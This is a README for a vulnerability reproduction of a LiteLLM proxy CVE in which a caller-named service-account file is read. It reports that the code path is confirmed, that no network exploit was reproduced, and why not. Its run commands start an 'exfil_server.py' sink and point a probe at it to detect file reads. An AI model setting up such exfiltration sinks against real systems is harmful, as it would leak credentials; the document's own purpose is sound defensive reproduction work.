# litellm-1.106.4 — CVE-2026-145672

**Status: code path confirmed, network exploit NOT reproduced.**

Reproduction work on **CVE-2026-145672** / [GHSA-w4c7-34wj-hqm8](https://github.com/BerriAI/litellm/security/advisories/GHSA-w4c7-34wj-hqm8),
a GCS service-account file read in the BerriAI LiteLLM proxy. The finding is BerriAI's.
Fixed in 1.103.10 / 1.104.8 / 1.105.6 / 1.106.5.

What this entry establishes: the code that reads a caller-named file existed and is gone
after the fix, measured across two version pairs with the verdict read off a sink. What it
does **not** establish: that a request can reach that code. Two guards were measured to
stand in the way, and the report is explicit about the gap rather than folding the two
claims together.

## What is here

| Path | What it is |
|---|---|
| `report/CVE-2026-145672.md` | the analysis, including §7 on what was not reproduced and why |
| `poc/code_path_probe.py` | **not a network PoC.** Runs inside the vendor image and measures the code path only. Says so in its own output |

No `captures/`. There is no network exchange to capture; see the report's §6 for why a pcap
here would record the harness and not the vulnerability.

## Run it

```bash
docker network create lab672

# a sink the target image can reach
docker run -d --name sink672 --network lab672 -p 9111:9100 \
  --entrypoint python3 litellm:1.88.5 /usr/local/bin/exfil_server.py --port 9100

for v in v1.103.9 v1.103.10 v1.106.4 v1.106.5; do
  docker run --rm --network lab672 \
    -v "$PWD/poc/code_path_probe.py:/tmp/probe.py:ro" \
    --entrypoint /app/.venv/bin/python3 ghcr.io/berriai/litellm:$v \
    /tmp/probe.py -u http://sink672:9100 --expect read
done
```

1.103.9 and 1.106.4: `RESULT 0 READ`. 1.103.10 and 1.106.5: `RESULT 1 NOT_READ`.

Exit codes: **0** read, **1** not read, **2** inconclusive.

## Why there is no end-to-end reproduction

Both obstacles are measured, not assumed, and both are in the report:

- `gcs_path_service_account` is in `_request_blocked_callback_params` and
  `_strip_client_callback_credentials` removes it from the request body and every client
  metadata slot before the callback code runs. Posting it in the body, in `metadata` or in
  `litellm_metadata` gets `Rejected Request: gcs_path_service_account is not allowed in
  request body` — with and without `allow_client_side_credentials: true`.
- `GCSBucketLogger.__init__` raises `GCS Bucket logging is a premium feature` unless
  `premium_user is True`, which needs a signed licence or a call to `license.litellm.ai`.

Manufacturing a licence — patching the binary, or standing up a fake verification server —
would test a configuration no customer runs, so it was not done. The report says so instead
of substituting a weaker test and calling it a reproduction.
